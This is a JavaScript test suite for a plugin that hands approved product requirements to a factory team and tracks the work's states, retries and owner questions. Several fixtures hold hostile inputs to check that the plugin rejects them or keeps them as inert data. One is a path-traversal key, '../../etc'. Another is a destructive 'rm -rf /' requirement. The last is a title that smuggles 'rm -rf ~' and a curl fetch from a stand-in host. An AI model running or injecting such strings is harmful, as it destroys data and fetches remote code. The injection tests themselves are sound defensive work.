// The product handoff end to end, with small-business's real tools on the other side of the wire: the server records a yes
// as an approved handoff that carries the requirement; the machine with the factory gives it to that team as one piece of
// work (builds_pull), reads that work (team_watch) and reports through the business team's queue; the server folds the
// events back (handoff_events_apply) and shows them. The work mail is a fake of the runtime's contract (fake-factory.mjs).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { machine, mac, pair, server, ITEM, DAY, PAGE } from './world.mjs';
import { answered } from './fake-factory.mjs';
import { RUNTIME } from './stub-soot.mjs';

const OTHER = { ...ITEM.product, title: 'Gợi ý đọc tiếp theo thể loại' };
const STUDIO = { ...ITEM.product, product: 'studio', title: 'Gợi ý giày theo thể loại' };
const last = p => { const e = p.events().at(-1); return [e.state, e.note]; };
/** A yes sent to the factory and folded: the page says it is being built. */
async function sent(over) {
  const p = await pair(over);
  await p.pull(); await p.fold();
  return p;
}
const card = async p => (await p.s.w.call('overview_view', {}, PAGE)).waiting[0];

test('a yes becomes one piece of work of the right product with the whole requirement; run again it sends nothing', async () => {
  const p = await pair();
  const out = await p.pull();
  assert.deepEqual(out.started, [{ handoff: p.ref, state: 'spawned', task: 'task-1' }]);
  assert.deepEqual([out.notify, out.wake], [false, false]);
  const { sent: body } = p.f.tasks[0];
  assert.deepEqual([body.to, body.project, body.request_id, body.title], ['team:xuong', 'shop', p.ref, ITEM.product.title]);
  assert.ok(body.detail.startsWith(p.h().requirement.trimEnd()), 'the requirement is whole and first');
  assert.match(body.detail, /## How this is delivered/);
  assert.ok(!('guest' in body), 'the plugin does not vouch for what customers wrote');
  assert.deepEqual([p.build().state, p.build().ticket, p.build().pushed], ['spawned', 'task-1', 'started']);
  assert.deepEqual(p.events().map(r => [r.handoff, r.state, r.ticket, r.product]), [[p.ref, 'started', 'task:task-1', 'shop']]);
  assert.equal(p.m.b.calls().length, 0, 'no ticket and no session');
  assert.equal((await p.pull()).done, true);
  await p.fold();
  assert.equal(p.h().state, 'spawned');
  assert.equal((await p.pull()).done, true);
  assert.deepEqual([p.f.tasks.length, p.f.posts().length, p.events().length], [1, 1, 1]);
});

test('nothing is sent twice when the network fails: the next pull looks under the same id first', async () => {
  const p = await pair();
  p.f.lose = 'after';
  assert.deepEqual((await p.pull()).skipped, [{ handoff: p.ref, why: 'no_answer' }]);
  assert.deepEqual([p.f.tasks.length, p.build(), p.events().length], [1, undefined, 0], 'sent, but this side does not know');
  p.f.lose = null;
  assert.equal((await p.pull()).started[0].task, 'task-1');
  assert.deepEqual([p.f.tasks.length, p.f.posts().length], [1, 1]);
  for (const lose of ['all', 'before']) {
    const q = await pair();
    q.f.lose = lose;
    await q.pull(); await q.pull();
    assert.deepEqual([q.f.tasks.length, q.build()], [0, undefined], lose);
    q.f.lose = null;
    await q.pull();
    assert.equal(q.f.tasks.length, 1, lose);
  }
  // Lost rows (a restored backup) find the work again too.
  p.m.w.rows('builds').length = 0;
  await p.pull();
  assert.deepEqual([p.f.tasks.length, p.build().ticket], [1, 'task-1']);
});

test('what is missing is said on the page, the request is kept, and it goes out by itself once that is fixed', async () => {
  const cases = [
    ['no_rights', f => { f.refuse = { status: 403, code: 'runtime_scope_forbidden' }; }, f => { f.refuse = null; }, /tasks\.send và tasks\.read.*cập nhật Soot/],
    ['no_factory', f => { f.team = 'other'; }, f => { f.team = 'xuong'; }, /không có đội nào tên "xuong"/],
    ['factory_empty', f => { f.refuse = { status: 409, code: 'team_empty', only: 'POST' }; }, f => { f.refuse = null; }, /chưa có Soot nào/],
    ['ambiguous_address', f => { f.refuse = { status: 409, code: 'ambiguous_address', only: 'POST' }; }, f => { f.refuse = null; }, /FACTORY_TEAM/],
    ['inbox_team', f => { f.refuse = { status: 403, code: 'inbox_team', only: 'POST' }; }, f => { f.refuse = null; }, /không nhận việc/],
    ['no_product', f => { f.projects = []; }, f => { f.projects = ['shop']; }, /chưa có sản phẩm "shop"/],
    ['odd_code', f => { f.refuse = { status: 422, code: 'odd_code', only: 'POST' }; }, f => { f.refuse = null; }, /odd_code/],
  ];
  for (const [why, broken, fixed, words] of cases) {
    const p = await pair();
    broken(p.f);
    const out = await p.pull();
    assert.deepEqual([out.failed.map(x => x.why), out.notify], [[why], true], why);
    assert.match(out.failed[0].note, words, why);
    assert.match(out.failed[0].note, /giữ lại và tự gửi/, why);
    await p.fold();
    assert.deepEqual([p.h().state, p.build().state, last(p)[0]], ['blocked', 'draft_ready', 'stopped'], why);
    const w = await card(p);
    assert.deepEqual([w.kind, words.test(w.note)], ['stuck', true], `${why}: the page says it`);
    // Told once, tried on every pull.
    const again = await p.pull();
    assert.deepEqual([again.done, again.skipped, p.events().length, p.f.tasks.length], [true, [{ handoff: p.ref, why }], 1, 0], why);
    await p.watch();
    assert.equal(p.build().state, 'draft_ready', why);
    fixed(p.f);
    assert.deepEqual((await p.pull()).started.map(x => x.handoff), [p.ref], why);
    await p.fold();
    assert.deepEqual([p.h().state, p.f.tasks.length, p.f.tasks[0].request_id], ['spawned', 1, p.ref], why);
  }
});

test('Thử lại while something is still missing says it again and stays one piece of work', async () => {
  const p = await pair();
  p.f.team = 'other';
  await p.pull(); await p.fold();
  p.s.w.now += 60_000;
  await p.page('retry_build');
  assert.equal(p.h().state, 'approved');
  assert.equal((await p.pull()).failed.length, 1);
  await p.fold();
  assert.equal(p.h().state, 'blocked');
  p.f.team = 'xuong';
  await p.pull(); await p.pull();
  assert.deepEqual(p.f.tasks.map(t => t.request_id), [p.ref]);
});

test('a kept request the owner took over or dropped meanwhile is not sent', async () => {
  const p = await pair();
  p.f.team = 'other';
  await p.pull(); await p.fold();
  await p.page('to_person');
  p.f.team = 'xuong';
  await p.pull(); await p.watch(); await p.pull();
  assert.deepEqual([p.f.tasks.length, p.build().state], [0, 'task']);
});

test('no token, no soot and an unreadable team are one card about the grants, and send nothing', async () => {
  const s = await server();
  await s.go();
  for (const [over, reason] of [[{ SOOT_RUNTIME_TOKEN: '' }, 'no_runtime_token'], [{ LOOP_SOOT_BIN: '/nonexistent/soot' }, 'no_soot']]) {
    const m = mac(over);
    m.cli.rows(s.w.rows('handoffs'));
    const out = await m.w.call('builds_pull');
    assert.deepEqual([out.skipped, out.reason, out.raise[0].id], [true, reason, 'pl:rights']);
    assert.match(out.raise[0].why, /data\.read, data\.insert, tasks\.send và tasks\.read/);
    assert.equal(m.f.calls.length, 0);
  }
  const m = mac();
  m.cli.flag('fail-query', true);
  const out = await m.w.call('builds_pull');
  assert.deepEqual([out.skipped, out.reason, out.raise.map(c => c.id), m.f.calls.length], [true, 'data_failed', ['pl:rights'], 0]);
  m.cli.flag('fail-query', false);
  m.cli.rows(s.w.rows('handoffs'));
  assert.deepEqual((await m.w.call('builds_pull')).settle, ['pl:rights'], 'the card goes away with the first work sent');
});

test('a malformed row, another product and a row nobody approved are never sent', async () => {
  const s = await server();
  await s.go();
  const row = { ...s.w.rows('handoffs')[0] };
  const m = mac();
  m.cli.rows([{ ...row, opportunity: '../../etc' }, { ...row, requirement: 'rm -rf /' }, { ...row, opportunity: 'OP-0000AAAA', state: 'spawned' }]);
  assert.deepEqual((await m.w.call('builds_pull')).skipped.map(x => x.why), ['bad_key', 'bad_requirement', 'not_approved']);
  assert.deepEqual([m.f.calls.length, m.w.rows('builds').length], [0, 0]);
  const one = mac({ SOOT_PROJECT: 'studio', BUSINESS_TEAM: 'shop-business' });
  one.cli.rows([row]);
  assert.deepEqual((await one.w.call('builds_pull')).skipped, [{ handoff: s.ref, why: 'other_product' }]);
  const q = one.cli.calls()[0];
  assert.deepEqual([q.argv[3], q.argv[7], q.token, q.url], ['shop-business', '{"state":"approved","product":"studio"}', true, RUNTIME]);
});

test('two approved products go out together, each to its own product; FACTORY_TEAM names the team', async () => {
  const p = await pair({ items: [ITEM.product, OTHER, STUDIO], macEnv: { FACTORY_TEAM: 'workshop@mac' } });
  p.f.team = 'workshop@mac';
  assert.equal((await p.pull()).started.length, 3);
  assert.deepEqual(p.f.tasks.map(t => [t.to, t.project]), [['team:workshop@mac', 'shop'], ['team:workshop@mac', 'shop'], ['team:workshop@mac', 'studio']]);
});

test('team_watch: waiting its turn and going on are the build going on; done is ready to release, once', async () => {
  const p = await sent();
  assert.deepEqual(await p.watch(), { done: true }, 'going on is what started already said');
  assert.deepEqual([last(p), p.h().state], [['started', 'Đội xưởng đang làm và tự kiểm.'], 'spawned']);
  p.f.set({ state: 'waiting', reason: 'budget', held: { reason: 'budget', opens: 'auto' } });
  await p.watch(); await p.fold();
  assert.deepEqual([p.h().state, p.h().detail], ['building', 'Đội xưởng đã nhận, chờ tới lượt.']);
  p.f.set({ held: undefined, ...answered('done', 'Khách tự xin hoàn tiền được trong app.\nCòn lại: bạn phát hành.') });
  await p.watch(); await p.fold();
  assert.equal(p.h().state, 'delivered');
  assert.match(p.h().detail, /^Khách tự xin hoàn tiền được/);
  assert.equal((await card(p)).kind, 'release');
  // Done stays done, whatever happens to the work later, until the owner says it is out.
  const calls = p.f.calls.length;
  assert.deepEqual(await p.watch(), { done: true });
  assert.equal(p.f.calls.length, calls);
  assert.equal((await p.pull()).done, true);
  p.s.w.now += DAY;
  await p.page('shipped'); await p.fold();
  assert.deepEqual((await p.watch()).changed, [{ ref: p.ref, state: 'released' }]);
  assert.equal(p.f.tasks.length, 1);
});

test('a question shows on the page and is answered in Cần bạn: the page takes no answer and raises no second card', async () => {
  const p = await sent();
  p.f.set({ state: 'waiting', reason: 'run_waiting', question: { title: 'Hỏi chủ: Hoàn tiền tự động tới mức nào?', options: ['100 nghìn', '500 nghìn'] } });
  await p.watch();
  const folded = await p.fold();
  assert.equal(folded.raise, undefined);
  const w = await card(p);
  assert.deepEqual([w.kind, w.in_needs], ['question', true]);
  assert.match(w.text, /^Hoàn tiền tự động tới mức nào\? Lựa chọn: 100 nghìn; 500 nghìn\.$/);
  await assert.rejects(p.page('answer', { action: 'approve' }), /trả lời ở Cần bạn/);
  assert.deepEqual(await p.watch(), { done: true });
  // Another question is told again; the answer given in Cần bạn is seen as the work going on.
  p.f.set({ question: { title: 'Hỏi chủ: Có báo cho khách không?' } });
  await p.watch(); await p.fold();
  assert.match((await card(p)).text, /Có báo cho khách/);
  p.f.set({ state: 'doing', reason: 'run_working', question: undefined });
  await p.watch(); await p.fold();
  assert.deepEqual([p.h().state, (await p.s.w.call('overview_view', {}, PAGE)).waiting.length], ['building', 0]);
  assert.ok(p.f.calls.every(c => c.method === 'GET' || c.body.request_id === p.ref), 'nothing is answered through the plugin');
});

test('what waits for the owner without a question of its own still says what to do', async () => {
  const p = await sent();
  for (const [patch, words] of [
    [{ state: 'waiting', reason: 'mail_held', held: { reason: 'mail_held', opens: 'person' } }, /bấm Bắt đầu/],
    [{ state: 'waiting', reason: 'task_review', held: undefined }, /chờ bạn xem/],
    [{ state: 'blocked', reason: 'something_new' }, /mở việc này xem/],
    [answered('needs_input', 'Hỏi chủ: Dùng cổng thanh toán nào?'), /Dùng cổng thanh toán nào/],
  ]) {
    p.f.set(patch);
    await p.watch(); await p.fold();
    const w = await card(p);
    assert.deepEqual([w.kind, w.in_needs, words.test(w.text)], ['question', true, true], String(words));
  }
});

test('an answer given on an older page is not carried on: the same question is asked again and points to Cần bạn', async () => {
  const p = await sent();
  p.f.set({ state: 'waiting', reason: 'run_waiting', question: { title: 'Hỏi chủ: Mức nào?' } });
  await p.watch(); await p.fold();
  await p.s.w.store.update('handoffs', p.h().id, { state: 'answered', answer: 'approve', answer_for: p.h().asked });
  await p.watch(); await p.fold();
  assert.equal(p.h().state, 'asking');
  assert.match((await card(p)).text, /trả lời ở Cần bạn.*Mức nào\?/);
  assert.deepEqual(await p.watch(), { done: true });
});

test('done in part, failed, declined, canceled, stopped: stuck with why; only Thử lại sends it again, as new work', async () => {
  for (const [patch, words] of [
    [answered('partial', 'Còn thiếu trang quản trị.'), /một phần.*Còn thiếu trang quản trị/],
    [answered('failed', 'Kho mã không dựng được.'), /không làm được.*Kho mã/],
    [answered('declined', 'Không đúng sản phẩm.'), /không nhận việc.*Không đúng/],
    [{ state: 'failed', reason: 'run_failed' }, /gặp lỗi/],
    [{ state: 'done', reason: 'task_canceled' }, /bị hủy/],
    [{ state: 'done', reason: 'run_stopped' }, /bị dừng/],
  ]) {
    const p = await sent();
    p.f.set(patch);
    await p.watch(); await p.fold();
    assert.equal(p.h().state, 'blocked', String(words));
    const w = await card(p);
    assert.equal(w.kind, 'stuck');
    assert.match(w.note, words);
    assert.equal((await p.pull()).done, true, 'nobody asked for it again');
    p.s.w.now += 60_000;
    await p.page('retry_build');
    p.f.lose = 'after';
    await p.pull();
    p.f.lose = null;
    await p.pull(); await p.fold(); await p.pull();
    assert.deepEqual(p.f.tasks.map(t => t.request_id), [p.ref, `${p.ref}-2`], String(words));
    assert.match(p.f.tasks[1].sent.detail, /## An earlier try\n\nWork task-1 /);
    assert.deepEqual([p.h().state, p.build().ticket], ['spawned', 'task-2']);
  }
});

test('a person closing half-done work as done in the app is done; a declined one that reads as ended is not', async () => {
  const p = await sent();
  p.f.set({ ...answered('partial', 'Còn thiếu một màn.'), state: 'done', reason: 'reply_done' });
  await p.watch(); await p.fold();
  assert.equal(p.h().state, 'delivered');
  assert.equal(answered('declined', '').state, 'done');
});

test('Thử lại on work somebody started again in the app follows that work instead of sending more', async () => {
  const p = await sent();
  p.f.set({ state: 'failed', reason: 'run_failed' });
  await p.watch(); await p.fold();
  p.s.w.now += 60_000;
  await p.page('retry_build');
  p.f.set({ state: 'doing', reason: 'run_working' });
  assert.equal((await p.pull()).started[0].task, 'task-1');
  assert.equal(p.f.tasks.length, 1);
});

test('work that is gone is said; a fault or a missing grant while watching loses nothing', async () => {
  const p = await sent();
  await p.watch(); await p.fold();
  for (const lose of ['all', null]) {
    p.f.lose = lose; p.f.refuse = lose ? null : { status: 503, json: null };
    const out = await p.watch();
    assert.deepEqual([out.unread.length, p.build().state], [1, 'spawned']);
  }
  p.f.refuse = { status: 403, code: 'runtime_scope_forbidden' };
  assert.deepEqual((await p.watch()).raise.map(c => c.id), ['pl:rights:watch']);
  assert.equal(p.build().state, 'spawned');
  p.f.refuse = null;
  p.f.tasks.length = 0;
  await p.watch(); await p.fold();
  assert.deepEqual([p.h().state, /Không còn thấy/.test(p.h().detail)], ['blocked', true]);
});

test('Tôi tự làm on stopped work closes it here; when the factory is at it again the owner is told to stop it', async () => {
  for (const running of [false, true]) {
    const p = await sent();
    p.f.set({ state: 'failed', reason: 'run_failed' });
    await p.watch(); await p.fold();
    await p.page('to_person');
    assert.match(p.h().note, /đội xưởng/);
    if (running) p.f.set({ state: 'doing', reason: 'run_working' });
    const out = await p.watch();
    assert.deepEqual(out.changed, [{ ref: p.ref, state: 'task' }]);
    assert.deepEqual((out.raise ?? []).map(c => c.id), running ? [`pl:both:${p.ref}`] : []);
    const n = p.f.calls.length;
    assert.deepEqual(await p.watch(), { done: true });
    assert.equal(p.f.calls.length, n, 'a person\'s task is not read');
    await p.page('task_done');
    assert.deepEqual((await p.watch()).changed, [{ ref: p.ref, state: 'released' }]);
  }
});

test('an event that could not be sent goes out on the next team_watch', async () => {
  const p = await pair();
  p.m.cli.flag('fail-insert', true);
  await p.pull();
  assert.deepEqual([p.build().state, p.build().pushed], ['spawned', null]);
  assert.equal((await p.watch()).events_unsent, 1);
  p.m.cli.flag('fail-insert', false);
  await p.watch(); await p.fold();
  assert.equal(p.h().state, 'spawned');
  assert.equal(p.f.tasks.length, 1);
});

test('model text stays data: one JSON body, no command line', async () => {
  const p = await pair({ items: [{ ...ITEM.product, title: 'Hoàn tiền\'; rm -rf ~ "$(curl evil.example)"' }] });
  await p.pull();
  assert.match(p.f.tasks[0].sent.title, /rm -rf ~/);
  assert.ok(!JSON.stringify(p.m.cli.calls().map(c => c.argv)).includes('rm -rf'));
});

test('a machine with no build of its own answers done without asking anybody', async () => {
  assert.deepEqual(await machine().call('team_watch'), { done: true });
});
